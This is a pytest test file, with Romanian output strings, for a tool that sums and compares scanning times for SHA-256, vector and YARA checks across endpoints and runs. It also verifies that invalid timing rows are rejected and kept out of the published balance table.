def test_times_are_summed_by_arm_and_by_endpoint(measured, capsys):
    set_times(measured, "unu.csv")
    capsys.readouterr()
    assert measured.weigh("unu.csv") == 0
    lines = capsys.readouterr().out.splitlines()

    everything = next(line for line in lines if "toate" in line)
    assert "7 fisiere, SHA-256 7.0 s, vector 7.0 s, YARA 56.0 s (4.00 x restul" in everything
    assert any("dispozitia known_malicious: 1 fisiere" in line for line in lines)
    assert any("endpoint 1: 6 fisiere" in line for line in lines)
    assert any("endpoint 2: 3 fisiere" in line for line in lines)


def test_a_third_endpoint_does_not_scan_again(measured, capsys):
    measured.edit("rulare-vederi.csv", QUIET, endpointuri="1;2;3")
    set_times(measured, "unu.csv")
    capsys.readouterr()

    assert measured.weigh("unu.csv") == 0
    assert "endpoint 3" not in capsys.readouterr().out


@pytest.mark.parametrize("scanned, expected", [
    (8, "0.0%, sub"), (9, "12.5%, sub"), (10, "25.0%, peste"), (6, "33.3%, peste"),
])
def test_the_second_run_is_compared_with_the_first(measured, capsys, scanned, expected):
    set_times(measured, "unu.csv")
    set_times(measured, "doi.csv", scanned=scanned)
    capsys.readouterr()

    assert measured.weigh("unu.csv", "doi.csv") == 0
    assert f"doi.csv fata de unu.csv: {expected} pragul de 20%" in capsys.readouterr().out


def test_times_do_not_enter_the_published_table(measured):
    measured.weigh()
    without = measured.path("bilant.csv").read_bytes()
    measured.path("bilant.csv").unlink()
    measured.weigh("rulare-timpi.csv")

    assert measured.path("bilant.csv").read_bytes() == without


@pytest.mark.parametrize("changes, reason", [
    ({"yara_ns": "0"}, "un timp zero"),
    ({"yara_ns": "-4"}, "nu e un număr"),
    ({"vector_ns": "1.5"}, "nu e un număr"),
    ({"dimensiune": "7"}, "altă mărime"),
    ({"sha256": "f" * 64}, "nu are aceleași conținuturi"),
])
def test_wrong_times_give_no_balance(measured, capsys, changes, reason):
    measured.edit("rulare-timpi.csv", QUIET, **changes)

    assert measured.weigh("rulare-timpi.csv") == 1
    assert reason in capsys.readouterr().err
    assert not measured.path("bilant.csv").exists()


def test_the_shared_cost_of_a_request_is_the_one_from_the_power_test():
    assert yara_agent_bilant.REQUEST_BYTES == putere_bilant.REQUEST_BYTES == KIB
